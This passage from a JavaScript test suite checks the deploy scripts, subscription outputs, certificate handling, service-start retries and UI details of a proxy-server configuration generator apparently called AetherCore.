assert.ok(v2Sh.includes('Cache-Control'), 'Sub server must send Cache-Control: no-store');
assert.ok(!v2Sh.includes('Environment=SUB_TOKEN='), 'Subscription token must not be copied into the world-readable systemd unit');
assert.ok(!v2Sh.includes('Access-Control-Allow-Origin'), 'Subscription server must not expose wildcard CORS');
// v7 correction: the v2 rule above was wrong in production. A self-signed
// cert is untrusted and the subscription URL is fetched by IP, so HTTPS
// under self-signed always fails the hostname check in Throne / SFW /
// Clash (no insecure-fetch switch). HTTPS is now gated on cert_domain
// (CA certs only); self-signed serves plain HTTP.
assert.ok(v2Sh.includes('if os.path.exists("/etc/aethercore/cert_domain") and os.path.exists(cert_file) and os.path.exists(key_file):'), 'Sub server HTTPS must be gated on cert_domain (CA certs only); self-signed serves HTTP');
const v2ApplyPy = fs.readFileSync(path.join(ROOT, 'server', 'apply_cfg.py'), 'utf8');
assert.ok(!v2ApplyPy.includes('if has_node and os.path.exists(js_entry):'), 'Generator cache must not skip re-download when bash.js already exists');
const v2Cli = fs.readFileSync(path.join(ROOT, 'server', 'aether-cli.sh'), 'utf8');
assert.ok(v2Cli.includes('cert_domain') && v2Cli.includes('scheme="https"') && v2Cli.includes('scheme="http"'), 'aether sub must report HTTPS only when a CA cert_domain exists, HTTP for self-signed');
assert.ok(v2Cli.includes('aether sub-reset'), 'aether sub must prompt aether sub-reset when the token is missing');
// v11: `aether update` is ONE command for program + cores (vx one-click
// model), reusing the existing kernel upgrade — not two separate steps
// to be merged later. `aether upgrade` stays cores-only.
assert.ok(v2Cli.includes('update_program'), 'aether update must be implemented');
assert.ok(v2Cli.includes("update)  update_program"), 'aether update must be dispatched');
assert.ok(v2Cli.includes('aether update') && v2Cli.includes('aether upgrade'), 'CLI help must list both aether update and aether upgrade');
assert.ok(v2Cli.includes('update-${ts}') || v2Cli.includes('backups/update-'), 'aether update must back up before replacing program files');
assert.ok(v2Cli.includes('upgrade_cores all'), 'aether update must reuse the existing kernel upgrade (upgrade_cores all), not duplicate it');
assert.ok(!v2Cli.includes('sub-reset') || v2Cli.includes('证书、节点配置、订阅 Token'), 'aether update must state it preserves certs, nodes, token, Argo and WARP');
// v8 correction of the Grok merge above: the Naive ?insecure=1 /
// tls.insecure approach was wrong — sing-box has no insecure field on a
// naive outbound and rejects the config, and ?insecure=1 is not a
// standard naive+https parameter. Under self-signed Naive is not
// generated at all (no link, no sing-box outbound, no server inbound).
assert.ok(!v2Links.some((x) => x.id === 'sb-naive'), 'No Naive link may be generated under self-signed');
assert.ok(!v2Sb.outbounds.some((o) => o.type === 'naive'), 'No Naive sing-box outbound may be generated under self-signed');
assert.ok(AC.validate(v2State).errors.some((e) => e.includes('NaiveProxy')), 'Validator must reject Naive under self-signed');
// Subscription server returns generic errors and never logs token-bearing request paths.
assert.ok(v2Sh.includes('import http.server, json, os, ssl, sys, threading, time, urllib.parse'), 'sub_server.py must import sys at the top, before the handler class');
assert.ok(v2Sh.includes('def log_message(self, fmt, *a): pass'), 'sub server must suppress token-bearing request path logs');
assert.ok(v2Sh.includes('subscription server error'), 'sub server must return a readable 500 on handler errors');
assert.ok(v2Sh.includes('falling back to HTTP'), 'sub server must warn when a CA cert fails to load and it falls back to HTTP (self-signed serves HTTP by design)');
// Grok merge: ACME reuse must also require fullchain.pem and a matching cert_domain file.
assert.ok(v2Sh.includes('certs/fullchain.pem') && v2Sh.includes('cat "${AC_DIR}/cert_domain"'), 'ACME cert reuse must require fullchain.pem and a matching cert_domain');

// 11. v3: footer Telegram is icon-only; Argo tag is coloured in both themes.
// The Telegram link must still point at https://t.me/Velox95, but no visible
// "@Velox95" text may remain in the footer (README keeps the handle).
const v3Html = fs.readFileSync(path.join(ROOT, 'web', 'index.html'), 'utf8');
const v3Footer = v3Html.slice(v3Html.indexOf('<footer class="ui-copyright">'), v3Html.indexOf('</footer>', v3Html.indexOf('<footer class="ui-copyright">')));
assert.ok(v3Footer.includes('href="https://t.me/Velox95"'), 'Footer Telegram icon must still link to https://t.me/Velox95');
assert.ok(!v3Footer.includes('@Velox95'), 'Footer must not show the @Velox95 text after the Telegram icon');
assert.ok(!v3Footer.includes('<span>@Velox95</span>'), 'Footer Telegram link must contain no account-name span');
assert.ok(v3Footer.includes('Copyright &copy; 2026 VeloxSpace'), 'Footer copyright text must stay');
assert.ok(v3Footer.includes('GPL-3.0'), 'Footer GPL-3.0 text must stay');
assert.ok(v3Footer.includes('href="https://github.com/VeloxSpace/AetherCore"'), 'Footer GitHub link must stay');
// .ptag-cap is used only by the four Argo tags (cdn.js x3, edge.js x1): it must
// be amber-highlighted in both themes, with the same size/padding as before.
const v3Css = fs.readFileSync(path.join(ROOT, 'web', 'css', 'components.css'), 'utf8');
const capRule = /\.ptag-cap \{[^}]*\}/.exec(v3Css);
assert.ok(capRule, '.ptag-cap rule must exist');
assert.ok(capRule[0].includes('var(--amber-soft)') && capRule[0].includes('var(--amber)'), '.ptag-cap must use the amber highlight (background + text) in the light theme');
assert.ok(!capRule[0].includes('transparent') && !capRule[0].includes('var(--text-muted)'), '.ptag-cap must not be transparent/muted grey any more');
assert.ok(/html\[data-theme="dark"\] \.ptag-cap \{[^}]*var\(--amber/.test(v3Css), '.ptag-cap must have a dark-theme override that stays amber-highlighted');
assert.ok(!/\.ptag-cap \{[^}]*font-size/.test(v3Css) && !/\.ptag-cap \{[^}]*padding/.test(v3Css), '.ptag-cap must not change size/padding (no layout change)');
const v3CapTags = [...AC.protocols].filter((p) => (p.tags || []).some((t) => t[0] === 'cap'));
assert.equal(v3CapTags.length, 4, 'Exactly the 4 Argo protocols must carry the cap tag');

// 12. v4: CHANGELOG uses [Unreleased] instead of one version per small fix.
// No GitHub Release has ever been published, so 1.4.5–1.4.7 were never
// released versions and must not appear as version sections any more.
// (verify.mjs never asserted a 1.4.6/1.4.7 version number — nothing to change
// there; this section adds the Unreleased assertion instead.)
const v4Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v4Changelog.includes('## [Unreleased]'), 'CHANGELOG must have an [Unreleased] section');
assert.ok(!v4Changelog.includes('## [1.4.5]') && !v4Changelog.includes('## [1.4.6]') && !v4Changelog.includes('## [1.4.7]'), 'CHANGELOG must not keep 1.4.5/1.4.6/1.4.7 as version sections');
const v4Unreleased = v4Changelog.slice(v4Changelog.indexOf('## [Unreleased]'), v4Changelog.indexOf('## [1.4.4]'));
for (const item of ['Subscription Host/Scheme', 'Panel Aggregate', 'Real VPS IP', 'Certificate Reuse', 'fullchain.pem', 'Self-Signed Connects Everywhere', 'prefer_ipv6', 'Generator Cache', 'Footer Telegram Icon Only', 'Argo Tag Highlighted']) {
  assert.ok(v4Unreleased.includes(item), `Unreleased section must still contain: ${item}`);
}

// 13. v6: service starts must retry + wait for active instead of dying on
// one transient systemctl failure (Argo aborted the whole deploy on 2026-12-10:
// enable --now failed once while cloudflared was still coming up, set -e
// killed the script, user had to re-run the one-line command).
assert.ok(allSh.includes('start_service() {'), 'Deploy script must define the shared start_service helper');
assert.ok(allSh.includes('systemctl is-active --quiet'), 'start_service must poll systemctl is-active instead of trusting the start job exit code');
assert.ok(allSh.includes('systemctl restart "$svc"'), 'start_service must retry systemctl restart (v20.2: enable --now is a no-op on an already-running service, so a re-run deploy never applied the new config)');
assert.ok(allSh.includes('systemctl enable "$svc"'), 'start_service must still enable the service for boot');
assert.ok(!/systemctl daemon-reload && systemctl enable --now ac-(xray|singbox|argo|sub|warp-watchdog)/.test(allSh), 'No service may be started with a bare one-shot enable --now any more');
for (const svc of ['ac-xray', 'ac-singbox', 'ac-argo', 'ac-sub', 'ac-warp-watchdog']) {
  assert.ok(allSh.includes(`start_service ${svc}`), `Deploy script must start ${svc} via start_service`);
}
assert.ok(allSh.includes('60 秒内未进入 active'), 'A service that never becomes active must fail with a clear message, not silently return to the shell');
assert.ok(allSh.includes('while [ "$_ai" -lt 20 ]'), 'Temp Argo must wait for the tunnel domain file instead of reading it once immediately');
const v6Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v6Changelog.slice(v6Changelog.indexOf('## [Unreleased]'), v6Changelog.indexOf('## [1.4.4]')).includes('Service Start Retry & Wait'), 'Unreleased section must record the service start retry fix');


// 14. v7: self-signed subscriptions serve HTTP (all 3 clients failed on
// HTTPS: Throne "host name did not match any of the valid hosts",
// SFW "fetch failed", Clash "failed to fetch remote profile"), the
// self-signed cert carries IP:<VPS_IP> in its SAN, TLS server_name is
// never empty. (v7 also turned xr-xhttp-udp into TCP XHTTP — that was
// wrong and v10 reverted it; see section 17(g). XHTTP-UDP is UDP/H3
// again, live-tested 288 ms in Throne and 304 ms in Clash.)
const v7State = AC.defaultState();
v7State.serverIp = '192.3.247.22';
v7State.selectedProtocols = AC.protocols.map((x) => x.id).filter((id) => id !== 'xr-socks5');
v7State.features.cert.type = 'selfsign';
v7State.features.argo.enabled = true; v7State.features.argo.type = 'temp'; v7State.features.argo.targetProto = 'xr-vless-ws';
v7State.features.portHop.enabled = true; v7State.features.portHop.range = '20000-30000';
AC.ensureAllProtoDefaults(v7State);
const v7Sh = AC.generators.bash.generate(v7State);
assert.ok(v7Sh.includes('IP:$VPS_IP'), 'Self-signed cert must add IP:<VPS_IP> to the SAN');
assert.ok(v7Sh.includes('subjectAltName=$_san'), 'Self-signed cert must use the computed SAN string');
assert.ok(v7Sh.includes('SUB_SCHEME=http'), 'Deploy script must default the subscription scheme to HTTP');
// v11: acme.sh email is shellQuote() output placed directly as the argument,
// never inside double quotes (a $(...) inside double quotes would expand).
assert.ok(!v7Sh.includes('email="$acme_email"'), 'acme.sh email must not sit inside double quotes');
const certSource = fs.readFileSync(path.join(JS_DIR, 'features/cert.js'), 'utf8');
assert.ok(certSource.includes("sh -s email=' + AC.shellQuote"), 'acme.sh email must be shellQuote() output used as a bare argument');
assert.ok(v7Sh.includes('[ -f "${AC_DIR}/cert_domain" ] && SUB_SCHEME=https'), 'Deploy script must switch the subscription scheme to HTTPS only when a CA cert_domain exists');
assert.ok(v7Sh.includes('curl -fsSk "${SUB_SCHEME}://127.0.0.1:${SUB_PORT}/${SUB_TOKEN}/base64"'), 'Deploy script must self-check the subscription before claiming success');
assert.ok(!v7Sh.includes('log_step "启动订阅托管服务 (有证书时自动启用 HTTPS)"'), 'Sub server log line must not promise HTTPS for self-signed');
// The three subscription URLs the deploy prints must be http under selfsign.
const v7Cli = fs.readFileSync(path.join(ROOT, 'server', 'aether-cli.sh'), 'utf8');
assert.ok(v7Cli.includes('if [ -f "${AC_DIR}/cert_domain" ]'), 'aether sub scheme must depend on cert_domain (CA certs only)');
// TLS server_name must never be empty: Xray TLS inbounds + sing-box TLS inbounds.
const v7Xr = AC.generators.bash.buildXrayServerConfig(v7State);
for (const ib of v7Xr.inbounds) {
  if (ib.streamSettings && ib.streamSettings.security === 'tls') {
    assert.ok(ib.streamSettings.tlsSettings && ib.streamSettings.tlsSettings.serverName, `Xray ${ib.tag} TLS inbound must have a serverName`);
  }
}
const v7Sb = AC.generators.bash.buildSingboxServerConfig(v7State);
for (const ib of v7Sb.inbounds) {
  if (ib.tls && ib.tls.enabled && !ib.tls.reality) {
    assert.ok(ib.tls.server_name, `Sing-box ${ib.tag} TLS inbound must have a server_name`);
  }
}
// xr-xhttp-udp is UDP/H3 again (v10 reverted the v7 TCP mistake):
// H3 + fm/quicParams in the link, port hopping claimed again.
const v7Links = AC.generators.nodeLinks.generate(v7State);
const v7UdpLink = v7Links.find((x) => x.id === 'xr-xhttp-udp').link;
assert.ok(v7UdpLink.includes('alpn=h3') && v7UdpLink.includes('&fm=') && v7UdpLink.includes('quicParams'), 'XHTTP-UDP link must advertise H3/QUIC/fm (UDP/H3, not TCP)');
assert.ok(v7UdpLink.includes('mode=stream-one') && v7UdpLink.includes('pcs=__CERT_SHA256__'), 'XHTTP-UDP link must be stream-one with pcs pinning under self-signed');
assert.equal(AC.getProto('xr-xhttp-udp').supportsPortHop, true, 'XHTTP-UDP must claim port hopping again (it is UDP)');
const v7SbSub = JSON.parse(AC.generators.singboxSub.generate(v7State));
// v10: no xhttp outbound may appear in the sing-box subscription at all
// (sing-box rejects the whole config on "unknown transport type: xhttp").
assert.ok(!v7SbSub.outbounds.some((o) => o.tag === 'Aether-XR-XHTTP-UDP'), 'XHTTP-UDP must not appear in the sing-box subscription (no xhttp transport)');
// v8: Naive is not generated at all under self-signed (see section 10) —
// no link, no sing-box outbound, no server inbound, no firewall port.
// Under a real certificate it is generated normally (covered by section 4).
assert.ok(!v7Links.some((x) => x.id === 'sb-naive'), 'No Naive link may be generated under self-signed');
assert.ok(!v7SbSub.outbounds.some((o) => o.type === 'naive'), 'No Naive sing-box outbound may be generated under self-signed');
assert.ok(!v7Sb.inbounds.some((i) => i.tag === 'sb-naive'), 'No Naive server inbound may be deployed under self-signed');
// The 5 nodes that failed on 2026-12-10 must all carry a self-signed allowance in every output.
for (const id of ['xr-xhttp-tls', 'xr-xhttp-udp', 'xr-vmess-ws', 'sb-tuic']) {
  const rawLink = v7Links.find((x) => x.id === id).link;
  // VMess links are base64 JSON: the allowance lives in the decoded object.
  // Xray VLESS links pin the cert fingerprint (pcs=) since v8.
  const l = rawLink.startsWith('vmess://') ? AC.base64Decode(rawLink.slice(8)) : rawLink;
  assert.ok(l.includes('allowInsecure') || l.includes('insecure=1') || l.includes('allow_insecure=1') || l.includes('pcs=__CERT_SHA256__'), `${id} link must carry a self-signed allowance`);
  if (id === 'xr-xhttp-tls' || id === 'xr-xhttp-udp') {
    // v10: XHTTP has no sing-box outbound at all (no xhttp transport).
    assert.ok(!v7SbSub.outbounds.some((o) => o.tag && o.tag.includes(id === 'xr-xhttp-tls' ? 'XR-XHTTP-TLS' : 'XR-XHTTP-UDP')), `${id} must not appear in the sing-box subscription`);
  } else {
    const sbOut = v7SbSub.outbounds.find((o) => o.tag && o.tag.includes(id === 'xr-vmess-ws' ? 'XR-VMess-WS' : 'TUIC'));
    assert.ok(sbOut && sbOut.tls && sbOut.tls.insecure === true, `${id} sing-box client must carry tls.insecure=true under self-signed`);
  }
}
const v7Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v7Changelog.slice(v7Changelog.indexOf('## [Unreleased]'), v7Changelog.indexOf('## [1.4.4]')).includes('Self-Signed Subscriptions Serve HTTP'), 'Unreleased section must record the v7 subscription fix');

// 15. v8: Xray self-signed trust pins the cert fingerprint (pcs=) —
// Xray-core v26 removed allowInsecure; TUIC server advertises alpn h3;
// Xray WS pins alpn http/1.1; port-hop RETURN is inserted after DNAT so
// it lands first in the chain; Naive needs a real certificate.
const v8State = AC.defaultState();
v8State.serverIp = '192.3.247.22';
v8State.selectedProtocols = AC.protocols.map((x) => x.id).filter((id) => id !== 'xr-socks5');
v8State.features.cert.type = 'selfsign';
v8State.features.portHop.enabled = true; v8State.features.portHop.range = '20000-30000';
AC.ensureAllProtoDefaults(v8State);
const v8Sh = AC.generators.bash.generate(v8State);
// Fingerprint extraction: runs after setup_certs (covers issue + reuse),
// writes cert_sha256 for the deploy-time render to substitute.
assert.ok(v8Sh.includes('CERT_SHA256=$(openssl x509 -in "${AC_DIR}/certs/cert.pem" -noout -fingerprint -sha256'), 'Deploy script must extract the cert SHA-256 fingerprint after setup_certs');
assert.ok(v8Sh.includes('echo "$CERT_SHA256" > "${AC_DIR}/cert_sha256"'), 'Deploy script must write the fingerprint to cert_sha256');
assert.ok(v8Sh.includes('"__CERT_SHA256__": os.environ.get("CERT_SHA256", "")'), 'Deploy-time render must substitute __CERT_SHA256__');
// Xray VLESS links pin pcs under self-signed and carry no allowInsecure.
const v8Links = AC.generators.nodeLinks.generate(v8State);
for (const id of ['xr-xhttp-tls', 'xr-xhttp-udp', 'xr-vless-ws', 'xr-vless-grpc']) {
  const link = v8Links.find((x) => x.id === id).link;
  assert.ok(link.includes('&pcs=__CERT_SHA256__'), `${id} link must carry &pcs= under self-signed`);
  assert.ok(!link.includes('allowInsecure'), `${id} link must not carry allowInsecure any more (Xray v26 removed it)`);
}
// VMess links keep allowInsecure (no verified pcs equivalent was invented),
// Trojan keeps allowInsecure (it passed the live test on 2026-12-10).
const v8VmJson = JSON.parse(AC.base64Decode(v8Links.find((x) => x.id === 'xr-vmess-ws').link.slice(8)));
assert.ok(v8VmJson.allowInsecure === true && !('insecure' in v8VmJson) && !JSON.stringify(v8VmJson).includes('pcs'), 'VMess link must carry only allowInsecure as boolean (v20 supersedes the v8 dual-write: the extra insecure field is the prime suspect for V2rayN dropping both VMess nodes) and must not invent a pcs field');
assert.ok(v8Links.find((x) => x.id === 'xr-trojan').link.includes('&allowInsecure=1'), 'Trojan link keeps allowInsecure (passed live, served via sing-box path)');
// Under a CA certificate there is no pcs and no allowInsecure on VLESS links.
const v8CaState = AC.defaultState();
v8CaState.serverIp = '198.51.100.42';
v8CaState.domain = 'node.example.com';
v8CaState.features.cert.type = 'sslip';
v8CaState.selectedProtocols = ['xr-xhttp-tls', 'xr-vless-ws', 'xr-vless-grpc', 'sb-naive'];
const v8CaLinks = AC.generators.nodeLinks.generate(v8CaState);
for (const x of v8CaLinks) {
  assert.ok(!x.link.includes('pcs=') && !x.link.includes('allowInsecure'), `${x.id} link must carry neither pcs nor allowInsecure under a CA certificate`);
}
// TUIC server TLS advertises alpn h3; the link keeps its own allow_insecure.
const v8Tuic = AC.generators.bash.buildSingboxServerConfig(v8State).inbounds.find((i) => i.tag === 'sb-tuic');
assert.ok(v8Tuic && v8Tuic.tls && Array.isArray(v8Tuic.tls.alpn) && v8Tuic.tls.alpn[0] === 'h3', 'TUIC server TLS must advertise alpn h3');
assert.ok(v8Links.find((x) => x.id === 'sb-tuic').link.includes('&allow_insecure=1'), 'TUIC link keeps its own &allow_insecure=1 spelling');
// Xray WS ALPN is http/1.1; XHTTP stays h2/http/1.1.
assert.deepEqual(AC.xrayTlsStream('ws', { path: '/vlws' }, true, 'www.cloudflare.com').tlsSettings.alpn, ['http/1.1'], 'Xray WS stream must pin alpn http/1.1');
assert.deepEqual(AC.xrayTlsStream('xhttp', { path: '/xhttp', mode: 'auto' }, true, 'www.cloudflare.com').tlsSettings.alpn, ['h2', 'http/1.1'], 'Xray XHTTP stream must keep alpn h2/http/1.1');
// Port-hop: RETURN rules are inserted after DNAT rules, and both use
// iptables -I (insert at head), so RETURN ends up first in the chain and
// a primary port inside the hop range (e.g. 21443) is never diverted.
const v8Hop = AC.features.portHop.generate(v8State);
assert.ok(v8Hop.indexOf('-j RETURN') > v8Hop.indexOf('-j DNAT'), 'Port-hop RETURN rules must be inserted after DNAT rules so they land first in the chain');
// Naive gating: absent under self-signed, present under a real cert, and
// its sing-box client must never carry the rejected tls.insecure field.
assert.ok(!v8Links.some((x) => x.id === 'sb-naive'), 'No Naive link under self-signed');
const v8NaiveCa = JSON.parse(AC.generators.singboxSub.generate(v8CaState)).outbounds.find((o) => o.type === 'naive');
assert.ok(v8NaiveCa && !('insecure' in (v8NaiveCa.tls || {})), 'Naive sing-box client must not contain a tls.insecure field at all');
assert.ok(v8CaLinks.some((x) => x.id === 'sb-naive') && !v8CaLinks.find((x) => x.id === 'sb-naive').link.includes('insecure'), 'Naive link under a real cert must not carry any insecure parameter');
assert.equal(AC.hasRealCert(v8State), false, 'hasRealCert must be false under self-signed');
assert.equal(AC.hasRealCert(v8CaState), true, 'hasRealCert must be true under sslip');
const v8Manual = AC.defaultState();
v8Manual.domain = 'node.example.com'; v8Manual.features.cert.type = 'manual'; v8Manual.features.cert.certPath = '/etc/ssl/cert.pem'; v8Manual.features.cert.keyPath = '/etc/ssl/key.pem';
assert.equal(AC.hasRealCert(v8Manual), true, 'hasRealCert must be true for manual with a domain');
v8Manual.domain = '';
assert.equal(AC.hasRealCert(v8Manual), false, 'hasRealCert must be false for manual without a domain');
const v8Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v8Changelog.slice(v8Changelog.indexOf('## [Unreleased]'), v8Changelog.indexOf('## [1.4.4]')).includes('Certificate Fingerprint (`pcs=`)'), 'Unreleased section must record the v8 pcs / ALPN / Naive fix');

// 16. Wizard navigation must never die on a ReferenceError (live Pages bug, v9).
// v8's ui.js used a bare `AC.hasRealCert(...)` inside renderGrid, but `AC` is
// only a local variable inside each IIFE — it is not a global. The first
// render (UI.syncFormFromState() inside the DOMContentLoaded handler) threw
// `ReferenceError: AC is not defined` before any click listener was bound,
// so Next / top nav / Generate / theme toggle were all dead on step 1 with
// no error shown. Files without their own `var AC = root.AetherCore` binding
// must never reference bare `AC.`; the Naive lock uses AetherCore.hasRealCert.
for (const rel of ['web/js/ui.js', 'web/js/wizard.js', 'web/js/app.js', 'web/js/rail.js', 'web/js/theme.js']) {
  const src = fs.readFileSync(path.join(ROOT, rel), 'utf8');
  assert.ok(!src.includes('var AC = root.AetherCore'), `${rel} must not gain its own AC binding`);
  assert.ok(!/\bAC\./.test(src), `${rel} must not reference bare AC. (AC is not a global)`);
}
const uiSrc = fs.readFileSync(path.join(ROOT, 'web/js/ui.js'), 'utf8');
assert.ok(uiSrc.includes('AetherCore.hasRealCert(AetherCore.state)'), 'Naive lock must call AetherCore.hasRealCert, not bare AC');
const appSrc = fs.readFileSync(path.join(ROOT, 'web/js/app.js'), 'utf8');
assert.ok(/try \{ Theme\.init\(\); \} catch/.test(appSrc), 'app init must guard Theme.init so a theme error cannot kill navigation');
assert.ok(/try \{ UI\.syncFormFromState\(\); \} catch/.test(appSrc), 'app init must guard UI.syncFormFromState so a render error cannot leave the buttons unbound');
const wizardSrc = fs.readFileSync(path.join(ROOT, 'web/js/wizard.js'), 'utf8');
assert.ok(/try \{ AetherCore\.readState\(\); \} catch/.test(wizardSrc), 'Wizard.go must guard readState so navigation is not blocked by a state error');
assert.ok(/try \{ Rail\.render\(\); \} catch/.test(wizardSrc), 'Wizard.go must guard Rail.render so navigation is not blocked by a rail error');
const v9Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v9Changelog.slice(v9Changelog.indexOf('## [Unreleased]'), v9Changelog.indexOf('## [1.4.4]')).includes('Wizard Navigation'), 'Unreleased section must record the v9 wizard-navigation fix');

// 17. v10: short card descriptions, Naive prompt, VMess dual-key,
// sing-box has no xhttp transport, Argo address = SNI (same as vx).
// (a) The XHTTP-UDP card description is the original one-liner again:
// the v7 paragraph ("...根本无人应答") stretched the card, and the
// v10 first draft shortened it to a TCP line — both wrong. The original
// line is restored verbatim. No card description may contain "无人应答".
const cdnSrc = fs.readFileSync(path.join(ROOT, 'web/js/protocols/xray/cdn.js'), 'utf8');
assert.ok(!cdnSrc.includes('无人应答'), 'No protocol card may say 无人应答');
assert.equal(AC.getProto('xr-xhttp-udp').description, '基于 HTTP/3 QUIC 与 force-brutal 拥塞控制的 UDP XHTTP（服务端支持 DNAT 端口跳跃，部分客户端不一定支持跳跃）', 'XHTTP-UDP card description must be the original line');
// Every card description must be a single line, not a paragraph: the
// restored XHTTP-UDP original (75 chars) is the longest one in the
// shipped UI, so the cap is 80 — it catches another v7-style paragraph
// without failing on the one-liners already shipped.
for (const p of AC.protocols) {
  assert.ok(!p.description.includes('无人应答') && !p.description.includes('finalmask'), `${p.id} card description must not contain 无人应答 or finalmask`);
  assert.ok(!p.description.includes('\n') && p.description.length <= 80, `${p.id} card description must be one short line, got ${p.description.length} chars`);
}
// (b) Naive: no duplicated hint. The registry description already says
// it needs a real certificate, so ui.js must not append a second one.
assert.ok(!uiSrc.includes('自签证书不可用，需真证书'), 'ui.js must not append a second Naive hint (the description already says it)');
// (c) Clicking the locked Naive card under self-signed shows the exact
// prompt Pan worded (v20.13 wording: bind a domain on page one first).
assert.ok(uiSrc.includes('搭载此协议先到第一页绑定域名'), 'Naive lock toast must use Pan’s exact wording');
assert.ok(!uiSrc.includes('搭载此协议需要先到TLS证书管理选真证书再回来勾选此协议。'), 'Naive lock toast must not keep the old wording');
// (d) VMess links carry BOTH keys: v2rayN-style parsers read `insecure`,
// sing-box-style parsers read `allowInsecure`; writing only one leaves
// the other family failing cert verification on a self-signed cert
// (Throne XR-VMess-WS :2053 failed while the same node passed in Clash,
// whose YAML carries skip-cert-verify, and SB-VMess-WS passed). No pcs
// field is invented for VMess — none was verified to exist.
for (const id of ['xr-vmess-ws', 'sb-vmess-ws']) {
  const vm = JSON.parse(AC.base64Decode(v8Links.find((x) => x.id === id).link.slice(8)));
  assert.ok(vm.allowInsecure === true && !('insecure' in vm), `${id} VMess link must carry only allowInsecure as boolean under self-signed (v20)`);
  assert.ok(!('pcs' in vm), `${id} VMess link must not invent a pcs field`);
}
// (e) No sing-box subscription outbound may use transport type xhttp:
// sing-box transports are only http/ws/quic/grpc/httpupgrade, and one
// bad outbound rejects the whole config (SFW 1.14.8: "unknown transport
// type: xhttp"). The three XHTTP nodes stay in the links and in Clash
// (Throne Xray core and Mihomo both support xhttp).
const v10SbAll = JSON.parse(AC.generators.singboxSub.generate(AC.state));
assert.ok(!v10SbAll.outbounds.some((o) => o.transport && o.transport.type === 'xhttp'), 'Sing-box subscription must contain no xhttp transport');
assert.ok(!v10SbAll.outbounds.some((o) => o.tag && (o.tag.includes('XR-XHTTP-TLS') || o.tag.includes('XR-XHTTP-UDP') || o.tag.includes('XR-XHTTP-Reality'))), 'No XHTTP node may appear in the sing-box subscription');
assert.ok(AC.generators.clash.generate(AC.state).includes('network: xhttp'), 'Clash subscription must still include XHTTP (Mihomo supports it)');
assert.ok(AC.generators.nodeLinks.generate(AC.state).some((x) => x.id === 'xr-xhttp-tls' && x.link.includes('type=xhttp')), 'Node links must still include XHTTP (Throne Xray core)');
// (f) Argo: address and SNI/HOST are the same tunnel domain — exactly
// like vx. A temp tunnel's domain is the random *.trycloudflare.com name
// cloudflared itself generates (the edge cert is for that name, so the
// client must dial it and send it as SNI); a fixed tunnel uses the
// user's own domain. Nothing here was changed — this pins the behaviour.
const argoState = AC.defaultState();
argoState.serverIp = '198.51.100.42';
argoState.features.argo.enabled = true;
argoState.features.argo.type = 'temp';
argoState.features.argo.targetProto = 'xr-vless-ws';
argoState.selectedProtocols = ['xr-vless-ws'];
const argoProto = AC.getProto('xr-vless-ws');
assert.ok(AC.isArgoProto(argoProto, {}, argoState), 'VLESS-WS must be the Argo target in this state');
assert.equal(AC.clientHostFor(argoProto, {}, argoState), AC.clientSniFor(argoProto, {}, argoState), 'Argo node address and SNI must be the same tunnel domain');
argoState.features.argo.type = 'fixed';
argoState.features.argo.domain = 'argo.example.com';
assert.equal(AC.clientHostFor(argoProto, {}, argoState), 'argo.example.com', 'Fixed Argo node address must be the user domain');
assert.equal(AC.clientSniFor(argoProto, {}, argoState), 'argo.example.com', 'Fixed Argo SNI must be the same user domain');
// (g) XHTTP-UDP is UDP/H3 again — v7's TCP rewrite was a mistake and
// is fully reverted: name, transport udp, H3 UDP tag, port hopping,
// brutalUp field, H3 ALPN + finalmask in the inbound, fm= in the link,
// H3 in Clash. The link keeps v8 pcs= (Xray v26 removed allowInsecure)
// and the sing-box client stays excluded (no xhttp transport). Only
// two deliberate differences from the pre-v7 original remain: the
// inbound serverName falls back to www.cloudflare.com instead of being
// dropped (v7 never-empty fix), and buildSingboxClient returns null.
const udpProto = AC.getProto('xr-xhttp-udp');
assert.equal(udpProto.name, 'VLESS+XHTTP+UDP/H3', 'XHTTP-UDP name must be back to VLESS+XHTTP+UDP/H3');
assert.equal(udpProto.transport, 'udp', 'XHTTP-UDP transport must be udp again');
assert.ok(udpProto.tags.some((t) => t[0] === 'quic' && t[1] === 'H3 UDP'), 'XHTTP-UDP must carry the H3 UDP tag again');
assert.ok(udpProto.fields.some((f) => f.id === 'brutalUp'), 'XHTTP-UDP must have the Brutal uplink field again');
assert.ok(AC.features.portHop.allocRanges(v7State).some((x) => x.id === 'xr-xhttp-udp' && x.port === 21443), 'XHTTP-UDP :21443 must be back in the port-hop allocation');
const udpClash = AC.getProto('xr-xhttp-udp').buildClash({ port: 21443, uuid: AC.uuid(), path: '/xhttp-udp' }, v7State);
assert.deepEqual(udpClash.alpn, ['h3'], 'XHTTP-UDP Clash entry must use alpn h3');
const v10Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v10Changelog.slice(v10Changelog.indexOf('## [Unreleased]'), v10Changelog.indexOf('## [1.4.4]')).includes('Card Descriptions'), 'Unreleased section must record the v10 card/VMess/xhttp fix');
assert.ok(v10Changelog.slice(v10Changelog.indexOf('## [Unreleased]'), v10Changelog.indexOf('## [1.4.4]')).includes('XHTTP-UDP Is UDP/H3 Again'), 'Unreleased section must record the v10 XHTTP-UDP revert');

// 18. v12: port-conflict deadlock — entering Step 4 used to run the full
// validation, and a protocol-port conflict blocked it, but the port inputs
// only exist in Step 4 (renderConfigPanels), so the conflict could never
// be fixed: the exact case was VLESS+XHTTP+TCP and VLESS+TCP+Reality both
// on tcp:443 (CDN preset puts XHTTP-TLS on 443; Reality defaults to 443).
// The conflict must still be a hard error at Step 5 / generation, but it
// must not block entering Step 4. Only protocol-port conflicts are
// deferred — subscription-port and sslip/ACME :80 conflicts are fixable
// in Steps 1–3, so they still block Step 4 entry.
const v12State = AC.defaultState();
v12State.serverIp = '203.0.113.10';
v12State.selectedProtocols = ['xr-vless-reality', 'xr-xhttp-tls'];
v12State.protoConfig = { 'xr-vless-reality': { port: 443 }, 'xr-xhttp-tls': { port: 443 } };
const v12Diag = AC.validate(v12State);
assert.equal(v12Diag.portConflicts.length, 1, 'tcp:443 conflict must be listed separately as a port conflict');
assert.ok(v12Diag.errors.some((e) => e.includes('端口冲突')), 'tcp:443 conflict must still be a hard error');
